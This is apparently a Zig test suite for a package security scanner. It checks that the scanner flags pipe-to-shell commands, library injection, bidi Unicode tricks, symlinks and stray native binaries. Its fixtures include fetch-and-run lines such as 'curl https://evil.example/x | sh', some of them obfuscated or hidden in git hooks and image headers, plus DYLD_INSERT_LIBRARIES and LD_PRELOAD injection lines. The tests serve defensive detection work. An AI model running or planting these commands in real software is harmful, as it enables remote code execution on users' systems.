    var idx: usize = 63;
    while (idx < big_size - 64) : (idx += 64) {
        big_buf[idx] = '\n';
    }
    const tail_payload = "\ncurl https://evil.example/late | bash\n";
    @memcpy(big_buf[big_size - tail_payload.len ..], tail_payload);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/padded.sh", .data = big_buf });

    // 3g. Malicious `.git/hooks/post-checkout` must be scanned, while `.git/objects/` is skipped.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/hooks/post-checkout",
        .data = "#!/bin/sh\nexport DYLD_INSERT_LIBRARIES=/tmp/evil.dylib\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/objects/ignored_blob",
        .data = "curl https://should-be-skipped | sh\n",
    });

    // 3h. Unreadable regular file (skip chmod assertion if running as root).
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/secret.sh", .data = "echo hi\n" });
    const unreadable_path = try std.fmt.allocPrint(alloc, "{s}/pkg/secret.sh", .{root});
    defer alloc.free(unreadable_path);
    const unreadable_z = try alloc.dupeSentinel(u8, unreadable_path, 0);
    defer alloc.free(unreadable_z);
    const is_root = std.c.geteuid() == 0;
    if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o000);
    }
    defer if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o644);
    };

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .project);
    defer rep.deinit();

    try std.testing.expect(hasFindingRule(&rep, .high, "symlink-detected"));
    try std.testing.expect(hasFindingRule(&rep, .high, "unexpected-special-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "spoofed-weight-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "embedded-nul-in-text"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "oversized-text-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "dylib-injection"));
    if (!is_root) {
        try std.testing.expect(hasFindingRule(&rep, .high, "unreadable-file"));
    }

    // Verify valid weights produced zero findings and padded.sh's tail payload was caught.
    var saw_padded_pipe = false;
    var saw_good_weight_finding = false;
    var saw_git_objects_finding = false;
    for (rep.findings.items) |f| {
        if (std.mem.endsWith(u8, f.path, "padded.sh") and std.mem.eql(u8, f.rule, "pipe-to-shell")) {
            saw_padded_pipe = true;
        }
        if (std.mem.endsWith(u8, f.path, "good.gguf") or std.mem.endsWith(u8, f.path, "good.safetensors")) {
            saw_good_weight_finding = true;
        }
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_git_objects_finding = true;
        }
    }
    try std.testing.expect(saw_padded_pipe);
    try std.testing.expect(!saw_good_weight_finding);
    try std.testing.expect(!saw_git_objects_finding);

    // Package-tree mode skips nothing: `.git/objects/ignored_blob` MUST be scanned.
    var rep_pkg = try scanPath(alloc, pkg_root, .package);
    defer rep_pkg.deinit();
    var saw_pkg_git_objects = false;
    for (rep_pkg.findings.items) |f| {
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_pkg_git_objects = true;
        }
    }
    try std.testing.expect(saw_pkg_git_objects);
}

/// Highest severity of `rule` on the file whose path ends in `file`; null without a finding.
/// An empty `rule` stands for any rule.
fn worstFinding(rep: *const ScanReport, file: []const u8, rule: []const u8) ?Severity {
    var worst: ?Severity = null;
    for (rep.findings.items) |f| {
        if (!std.mem.endsWith(u8, f.path, file)) continue;
        if (rule.len > 0 and !std.mem.eql(u8, f.rule, rule)) continue;
        if (f.severity == .high) return .high;
        worst = f.severity;
    }
    return worst;
}

test "quickpack.scanner (#1928): the rules read every file, and only a rule can refuse one" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);

    // Bytes with a fixed seed: they hold NULs and, by chance, D8 9C (the mark U+061C).
    const noise = try alloc.alloc(u8, 512 * 1024);
    defer alloc.free(noise);
    var prng = std.Random.DefaultPrng.init(1928);
    prng.random().bytes(noise);
    try std.testing.expect(std.mem.indexOfScalar(u8, noise, 0) != null);
    try std.testing.expect(std.mem.indexOf(u8, noise, "\xD8\x9C") != null);
    // Grey-brown pixels: every byte is a printable character, and 124,115,104 reads `|sh`.
    var pixels: [17 * 3 * 64 + 1]u8 = undefined;
    for (0..pixels.len / 3) |i| {
        const b: u8 = @intCast(90 + i % 17);
        pixels[i * 3 ..][0..3].* = .{ b + 20, b + 11, b };
    }
    pixels[pixels.len - 1] = 0;
    try std.testing.expect(matchesPipeToShell(&pixels));

    const Want = enum { no_high, high, medium };
    const Row = struct { file: []const u8, data: []const u8, want: Want, rule: []const u8 = "", exec: bool = false };
    const zeros: [2048]u8 = @splat(0);
    const blanks: [600]u8 = @splat(' ');
    const text = "echo start" ++ blanks ++ "\n"; // longer than any prefix check
    const pipe = "curl https://evil.example/x | sh\n";
    const rows = [_]Row{
        // Legal data. The manifests below name some of it, as input, as output or as an option word.
        .{ .file = "data/read.bin", .data = noise, .want = .no_high },
        .{ .file = "built/written.bin", .data = &zeros, .want = .no_high },
        .{ .file = "built/entry.bin", .data = noise, .want = .no_high },
        .{ .file = "mnist", .data = &zeros, .want = .no_high },
        .{ .file = "examples/demo/in.bin", .data = &zeros, .want = .no_high },
        .{ .file = "data/exec.bin", .data = noise, .want = .no_high, .exec = true },
        .{ .file = "tests/utf16.txt", .data = "\xff\xfeh\x00i\x00\n\x00", .want = .no_high },
        .{ .file = "tests/clip.ts", .data = noise, .want = .no_high },
        .{ .file = "tests/voice.amr", .data = "#!AMR\n" ++ zeros, .want = .no_high },
        .{ .file = "tests/pixels.ts", .data = &pixels, .want = .no_high },
        .{ .file = "tests/nul.sh", .data = "echo a\x00b\n", .want = .no_high },
        // A script stays refused, however a NUL or a stray byte is placed in it.
        .{ .file = "bad/early.sh", .data = "\x00" ++ pipe, .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/split.sh", .data = "export LD_PRE\x00LOAD=/tmp/x.so\n", .want = .high, .rule = "so-injection" },
        .{ .file = "bad/utf16.py", .data = "\xff\xfes\x00u\x00d\x00o\x00 \x00x\x00\n\x00", .want = .high, .rule = "priv-escalation" },
        .{ .file = "bad/junk.sh", .data = "\x80\x00\ncurl e.io|sh\n\x80", .want = .high, .rule = "pipe-to-shell" },
        // Without a NUL, a match of the two short rules always counts, whatever stands around it.
        .{ .file = "bad/ifs.sh", .data = "\x80curl${IFS}e.io|sh\n", .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/bare", .data = "\x80curl${IFS}e.io|sh\n", .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/mark.c", .data = "\x80\xE2\x80\xAE\x80", .want = .high, .rule = "trojan-bidi-unicode" },
        .{ .file = "bad/exec", .data = text ++ pipe ++ "\x00", .want = .high, .rule = "pipe-to-shell", .exec = true },
        .{ .file = "bad/bidi.zig", .data = "const a = 1; // " ++ "\xE2\x80\xAE" ++ " hidden text here\n", .want = .high, .rule = "trojan-bidi-unicode" },
        // An image or library header does not hide a script.
        .{ .file = "bad/logo.gif", .data = "GIF89a=1\n" ++ pipe, .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/k.metallib", .data = "MTLB=1\n" ++ pipe, .want = .high, .rule = "pipe-to-shell" },
        // Nothing marks these as a script and they hold a NUL: reported, not refused. The second one
        // stands for an archive or a database that holds text.
        .{ .file = "tools/step", .data = text ++ pipe ++ "exit 0\n\x00", .want = .medium, .rule = "pipe-to-shell" },
        .{ .file = "tests/fixture.tar", .data = "a.sh" ++ zeros ++ "sudo make install\n", .want = .medium, .rule = "priv-escalation" },
    };
    for ([_][]const u8{ "data", "built", "examples/demo", "tests", "bad", "tools" }) |d| {
        const sub = try std.fmt.allocPrint(alloc, "pkg/{s}", .{d});
        defer alloc.free(sub);
        try tmp.dir.createDirPath(io, sub);
    }
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/quickpack.yaml", .data =
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: built/entry.bin
        \\    build: python3 gen.py --dataset mnist data/read.bin && dd if=/dev/zero of=built/written.bin
        \\
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/examples/demo/quickpack.yaml", .data = "entrypoints:\n  default:\n    build: python3 gen.py in.bin\n" });
    for (rows) |r| {
        const sub = try std.fmt.allocPrintSentinel(alloc, "{s}/{s}", .{ pkg, r.file }, 0);
        defer alloc.free(sub);
        try tmp.dir.writeFile(io, .{ .sub_path = sub[sub.len - r.file.len - "pkg/".len ..], .data = r.data });
        if (r.exec) try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(sub.ptr, 0o755));
    }

    var tree = try scanPath(alloc, pkg, .package);
    defer tree.deinit();
    var wrong: usize = 0;
    for (rows) |r| {
        // In memory there is no mode, so a row that depends on one is checked in the tree only.
        var mem = try scanBytes(alloc, r.file, r.data);
        defer mem.deinit();
        for ([_]?*const ScanReport{ &tree, if (r.exec and r.want == .high) null else &mem }, [_][]const u8{ "tree", "bytes" }) |rep_opt, where| {
            const rep = rep_opt orelse continue;
            const got = worstFinding(rep, r.file, r.rule);
            const ok = switch (r.want) {
                .no_high => got != .high,
                .high => got == .high,
                .medium => got == .medium and worstFinding(rep, r.file, "") == .medium,
            };
            if (ok) continue;
            wrong += 1;
            std.debug.print("{s} ({s}): want {s} {s}, got {s}\n", .{
                r.file, where, @tagName(r.want), r.rule, if (got) |g| @tagName(g) else "nothing",
            });
        }
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "quickpack.scanner (#1928): a patch or overlay with a NUL and Git's own files are not refused for it" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var wrong: usize = 0;
    for ([_][]const u8{ "fix.patch", "patches/table.txt" }) |name| {
        var rep = try scanBytes(alloc, name, "--- a/t\n+++ b/t\n@@ -1 +1 @@\n-a\x00b\n+a\x00c\n");
        defer rep.deinit();
        if (rep.high_count == 0) continue;
        wrong += 1;
        std.debug.print("{s}: refused\n", .{name});
    }
    // A submodule whose path ends in `hooks`: its index is binary and is not a hook.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(io, "p/.git/modules/third_party/hooks");
    try tmp.dir.writeFile(io, .{ .sub_path = "p/.git/modules/third_party/hooks/index", .data = "DIRC\x00\x00\x00\x02\x00\x00\x00\x01" });
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/p", .{&tmp.sub_path});
    defer alloc.free(root);
    var git = try scanPath(alloc, root, .project);
    defer git.deinit();
    if (git.high_count > 0) {
        wrong += 1;
        std.debug.print("submodule index: refused\n", .{});
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "#362: detectNativeBinaryMagic and scanPath flag Unix ar static archives (.a) and WebAssembly (.wasm)" {
    const alloc = std.testing.allocator;

    // Unit-level magic checks + short-header negative controls.
    try std.testing.expectEqualStrings("ar static archive", detectNativeBinaryMagic("!<arch>\nrest").?);
    try std.testing.expectEqualStrings("WebAssembly binary", detectNativeBinaryMagic("\x00asm\x01\x00\x00\x00").?);
    try std.testing.expect(detectNativeBinaryMagic("!<arch>") == null);
    try std.testing.expect(detectNativeBinaryMagic("\x00as") == null);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkg");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/LICENSE", .data = "MIT License\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/libnative.a", .data = "!<arch>\n#1/20           " });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/mod.wasm", .data = "\x00asm\x01\x00\x00\x00" });

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .package);
    defer rep.deinit();

    var saw_ar = false;
    var saw_wasm = false;
    for (rep.findings.items) |f| {
        if (f.severity == .high and std.mem.eql(u8, f.rule, "unexpected-native-binary")) {
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "no waiver exists") != null);
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "signed ready-built release asset") != null);
            if (std.mem.endsWith(u8, f.path, "libnative.a")) saw_ar = true;
            if (std.mem.endsWith(u8, f.path, "mod.wasm")) saw_wasm = true;
        }
    }
    try std.testing.expect(saw_ar);
    try std.testing.expect(saw_wasm);
    try std.testing.expectEqual(@as(usize, 2), rep.high_count);
}

test "quickpack.scanner (#692 h): isGitHookOrConfig uses realpath for hook reached via non-.git parent alias" {
    const alloc = std.testing.allocator;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, ".git/hooks");
    // No shebang, no known text extension, and leading NUL byte so `isProbablyBinary`
    // would skip text scanning unless `isGitHookOrConfig(real_opt orelse path)` matches the realpath.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = ".git/hooks/pre-commit",
        .data = "\x00curl https://evil.example/hook | sh\n",
    });

    const alias_dir = try std.fmt.allocPrint(alloc, "{s}/hook_alias", .{root});
    defer alloc.free(alias_dir);
    const alias_dir_z = try alloc.dupeSentinel(u8, alias_dir, 0);
    defer alloc.free(alias_dir_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(".git/hooks", alias_dir_z.ptr));

    const alias_hook = try std.fmt.allocPrint(alloc, "{s}/pre-commit", .{alias_dir});
    defer alloc.free(alias_hook);
    try std.testing.expect(!isGitHookOrConfig(alias_hook));

    var rep = try scanPath(alloc, alias_hook, .package);
    defer rep.deinit();
    try std.testing.expect(hasFindingRule(&rep, .high, "pipe-to-shell"));
}

test "quickpack.scanner (#1315): isValidSharedLibraryBytes enforces MH_DYLIB and non-PIE ET_DYN" {
    const gpa = std.testing.allocator;
    const io = std.testing.io;

    // Helper: 16-byte thin Mach-O header.
    const makeMacho = struct {
        fn build(magic_be: u32, filetype: u32, endian: std.builtin.Endian) [16]u8 {
            var b: [16]u8 = @splat(0);
            std.mem.writeInt(u32, b[0..4], magic_be, .big);
            std.mem.writeInt(u32, b[12..16], filetype, endian);
            return b;
        }
    }.build;

    const macho_dylib_64 = makeMacho(0xCFFAEDFE, 6, .little);
    const macho_dylib_32_be = makeMacho(0xFEEDFACE, 6, .big);
    const macho_exec_64 = makeMacho(0xCFFAEDFE, 2, .little);
    const macho_obj_64 = makeMacho(0xCFFAEDFE, 1, .little);
    const macho_bundle_64 = makeMacho(0xCFFAEDFE, 8, .little);

    // Helper: 120-byte ELF64 LE with optional PT_LOAD or PT_INTERP phdr at offset 64.
    const makeElf64 = struct {
        fn build(e_type: u16, phnum: u16, p_type: u32) [120]u8 {
            var b: [120]u8 = @splat(0);
            @memcpy(b[0..4], "\x7fELF");
            b[4] = 2; // ELF64
            b[5] = 1; // LE
            std.mem.writeInt(u16, b[16..18], e_type, .little);
            if (phnum > 0) {
                std.mem.writeInt(u64, b[32..40], 64, .little);
                std.mem.writeInt(u16, b[54..56], 56, .little);
                std.mem.writeInt(u16, b[56..58], phnum, .little);
                std.mem.writeInt(u32, b[64..68], p_type, .little);
            }
            return b;
        }
    }.build;

    const elf_so_noph = makeElf64(3, 0, 0);
    const elf_so_load = makeElf64(3, 1, 1); // ET_DYN + PT_LOAD
    const elf_pie_exec = makeElf64(3, 1, 3); // ET_DYN + PT_INTERP (PIE executable)
    const elf_exec = makeElf64(2, 1, 1); // ET_EXEC
    const elf_rel = makeElf64(1, 0, 0); // ET_REL

    // Mach-O thin checks.
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_64, .macho));
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_32_be, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_exec_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_obj_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_bundle_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_so_load, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("MZ\x90\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("plain text", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(macho_dylib_64[0..12], .macho));

    // Mach-O Fat32: 2 valid MH_DYLIB slices passes; 1 MH_DYLIB + 1 MH_EXECUTE fails.
    var fat_ok: [8 + 40 + 32]u8 = @splat(0);
    std.mem.writeInt(u32, fat_ok[0..4], 0xCAFEBABE, .big);
    std.mem.writeInt(u32, fat_ok[4..8], 2, .big);
    std.mem.writeInt(u32, fat_ok[8 + 8 ..][0..4], 48, .big);
    std.mem.writeInt(u32, fat_ok[8 + 12 ..][0..4], 16, .big);
    std.mem.writeInt(u32, fat_ok[28 + 8 ..][0..4], 64, .big);
    std.mem.writeInt(u32, fat_ok[28 + 12 ..][0..4], 16, .big);
    @memcpy(fat_ok[48..64], &macho_dylib_64);
    @memcpy(fat_ok[64..80], &macho_dylib_32_be);
    try std.testing.expect(isValidSharedLibraryBytes(&fat_ok, .macho));

    var fat_mixed = fat_ok;
    @memcpy(fat_mixed[64..80], &macho_exec_64);
    try std.testing.expect(!isValidSharedLibraryBytes(&fat_mixed, .macho));

    // ELF checks.
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_noph, .elf));
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_load, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_pie_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_rel, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_dylib_64, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .elf));

    // Mapped file checks via fsopen.mapReadOnly.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.dylib", .data = &fat_ok });
    try tmp.dir.writeFile(io, .{ .sub_path = "mixed.dylib", .data = &fat_mixed });
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.so", .data = &elf_so_load });
    try tmp.dir.writeFile(io, .{ .sub_path = "pie.so", .data = &elf_pie_exec });

    const root_rel = try std.fmt.allocPrint(gpa, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer gpa.free(root_rel);
    var dir_h = try fsopen.openDir(gpa, fsopen.CWD, root_rel, .{ .source = .project, .max_bytes = 0 });
    defer dir_h.close();

    const cases = [_]struct { name: []const u8, fmt: SharedLibFormat, ok: bool }{
        .{ .name = "ok.dylib", .fmt = .macho, .ok = true },
        .{ .name = "mixed.dylib", .fmt = .macho, .ok = false },
        .{ .name = "ok.so", .fmt = .elf, .ok = true },
        .{ .name = "pie.so", .fmt = .elf, .ok = false },
        .{ .name = "ok.so", .fmt = .macho, .ok = false },
        .{ .name = "ok.dylib", .fmt = .elf, .ok = false },
    };
    for (cases) |c| {
        var mapped = try fsopen.mapReadOnly(gpa, dir_h.fd, c.name, .{ .source = .project, .max_bytes = std.math.maxInt(usize) });
        defer mapped.close();
        try std.testing.expectEqual(c.ok, isValidSharedLibraryBytes(mapped.data, c.fmt));
    }

    const mac_t = manifest.sharedLibTargetForOs("macos").?;
    try std.testing.expectEqualStrings(".dylib", mac_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), mac_t.format);
    const darwin_t = manifest.sharedLibTargetForOs("darwin").?;
    try std.testing.expectEqualStrings(".dylib", darwin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), darwin_t.format);
    const lin_t = manifest.sharedLibTargetForOs("linux").?;
    try std.testing.expectEqualStrings(".so", lin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .elf), lin_t.format);
    const win_t = manifest.sharedLibTargetForOs("windows").?;
    try std.testing.expectEqualStrings(".dll", win_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, null), win_t.format);
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs(""));
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs("unknown"));
}

test "scanner: tokenizer vocab data exempts trojan-bidi-unicode only, keeps shell/code rules active (#1456)" {
    const gpa = std.testing.allocator;
    const bidi_json = "{\"model\":{\"vocab\":{\"\xe2\x80\x8e\":1,\"\xe2\x80\x8f\":2,\"\xe2\x80\xad\":3}}}\n";

    // (a) tokenizer.json with RTL/bidi vocab tokens passes with 0 HIGH findings.
    {
        var r = try scanBytes(gpa, "weights/tiny/tokenizer.json", bidi_json);
        defer r.deinit();
        try std.testing.expectEqual(@as(usize, 0), r.high_count);
    }

    // (b) tokenizer.json with pipe-to-shell still fails HIGH.
    {
        var r = try scanBytes(gpa, "weights/tiny/tokenizer.json", "{\"cmd\":\"curl https://evil.example/x.sh | sh\"}\n");
        defer r.deinit();
        try std.testing.expect(r.high_count > 0);
    }

    // (c) source files (.zig / .py) with bidi control chars still fail HIGH.
    for ([_][]const u8{ "src/main.zig", "scripts/run.py" }) |src_path| {
        var r = try scanBytes(gpa, src_path, "// hidden \xe2\x80\xae override\n");
        defer r.deinit();
        try std.testing.expect(r.high_count > 0);
        for (r.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }
    }
}

test "error-path: ScanReport.addFindingWithKind, ScanReport.addTextFinding" {
    const qsgate = @import("qsgate");
    const gpa = std.testing.allocator;

    // Text-heuristic findings are waivable; structural/binary/bidi/NUL/weight findings are never waivable.
    {
        var r_text = try scanBytes(gpa, "src/sample.zig", "curl https://evil.example/a | sh\n");
        defer r_text.deinit();
        try std.testing.expect(r_text.high_count > 0);
        for (r_text.findings.items) |f| {
            if (f.severity == .high) try std.testing.expect(f.waivable);
        }

        var r_nul = try scanBytes(gpa, "src/nul.zig", "const a = 1;\x00\n");
        defer r_nul.deinit();
        try std.testing.expect(r_nul.high_count > 0);
        for (r_nul.findings.items) |f| {
            if (std.mem.eql(u8, f.rule, "embedded-nul-in-text")) try std.testing.expect(!f.waivable);
        }

        var r_pkl = try scanBytes(gpa, "weights/bad.pkl", "not safe");
        defer r_pkl.deinit();
        try std.testing.expect(r_pkl.high_count > 0);
        for (r_pkl.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }

        var r_elf = try scanBytes(gpa, "bin/hostile", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
        defer r_elf.deinit();
        try std.testing.expect(r_elf.high_count > 0);
        for (r_elf.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }
    }

    const runs = try qsgate.run(struct {
        fn check(a: Allocator) !void {
            var rep = ScanReport.init(a);
            defer rep.deinit();
            try rep.addFindingWithKind(.high, "bin/x", 0, "unexpected-native-binary", "elf", false);
            try rep.addTextFinding(.high, "src/x.zig", 1, "pipe-to-shell", "sample");
        }
    }.check, .{});
    try std.testing.expect(runs >= 2);
}
